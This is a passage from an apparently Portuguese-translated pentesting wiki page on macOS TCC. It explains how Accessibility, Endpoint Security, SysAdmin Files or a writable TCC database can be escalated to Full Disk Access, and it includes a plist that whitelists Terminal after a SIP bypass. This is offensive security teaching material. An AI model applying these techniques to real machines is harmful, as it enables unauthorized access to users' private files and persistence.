    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` para FDA\*

Confira esta página para ver alguns [**payloads para abusar das permissões de Acessibilidade**](macos-tcc-payloads.md#accessibility) para escalar privilégios até FDA\* ou, por exemplo, executar um keylogger.

### <span class="translation-source-anchor" id="endpoint-security-client-para-fda"></span><span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Cliente do Endpoint Security para FDA**

Se você tem **`kTCCServiceEndpointSecurityClient`**, você tem FDA. Fim.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File para FDA

**`kTCCServiceSystemPolicySysAdminFiles`** permite **alterar** o atributo **`NFSHomeDirectory`** de um usuário, o que muda sua pasta pessoal e, portanto, permite **contornar o TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Banco de dados TCC do usuário para FDA

Ao obter **permissões de escrita** no banco de dados **TCC do usuário**, você **não consegue** conceder a si mesmo permissões de **`FDA`**; somente o banco de dados do sistema pode concedê-las.

Mas você pode, **pode** conceder a si mesmo **`Automation rights to Finder`** e abusar da técnica anterior para escalar privilégios até FDA\*.

### <span class="translation-source-anchor" id="fda-para-permissões-tcc"></span><span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA para permissões do TCC**

O nome de **Full Disk Access** no TCC é **`kTCCServiceSystemPolicyAllFiles`**

Não acho que isso seja uma verdadeira escalada de privilégios, mas, caso seja útil: se você controlar um programa com FDA, poderá **modificar o banco de dados TCC do usuário e conceder a si mesmo qualquer acesso**. Isso pode ser útil como técnica de persistência caso você venha a perder suas permissões de FDA.

### <span class="translation-source-anchor" id="sip-bypass-para-contornar-o-tcc"></span><span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Bypass de SIP para bypass de TCC**

O **banco de dados TCC** do sistema é protegido pelo **SIP**; por isso, somente processos com os **entitlements indicados poderão modificá-lo**. Portanto, se um atacante encontrar um **bypass de SIP** para um **arquivo** (conseguir modificar um arquivo protegido pelo SIP), ele poderá:

- **Remover a proteção** de um banco de dados TCC e conceder a si mesmo todas as permissões do TCC. Ele poderia abusar, por exemplo, de qualquer um destes arquivos:
  - O banco de dados TCC do sistema
  - REG.db
  - MDMOverrides.plist

No entanto, há outra maneira de usar esse **bypass de SIP para contornar o TCC**: o arquivo `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` é uma lista de permissões de aplicativos que precisam de uma exceção do TCC. Portanto, se um atacante conseguir **remover a proteção do SIP** desse arquivo e adicionar seu **próprio aplicativo**, o aplicativo poderá contornar o TCC.\
Por exemplo, para adicionar o Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Bypasses do TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Uma análise aprofundada do TCC.db do macOS - Blog da Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script para rastrear com.apple.macl (Gist de brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Como rastrear e lidar com com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Contornando as proteções de privacidade do usuário do TCC do macOS por acidente e intencionalmente](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Alterar o diretório pessoal e contornar o TCC, também conhecido como CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [Injeção de SQL no TCC: e por que isso (provavelmente) não representou um risco de segurança (desta vez)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Localização e obtenção do TCC.db no macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Configurando o App Sandbox do macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Permissão de acesso à câmera](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Configurações do payload de gerenciamento de dispositivos para o controle da política de preferências de privacidade de dispositivos Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Análise de uma invasão no macOS, da isca ao comprometimento](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
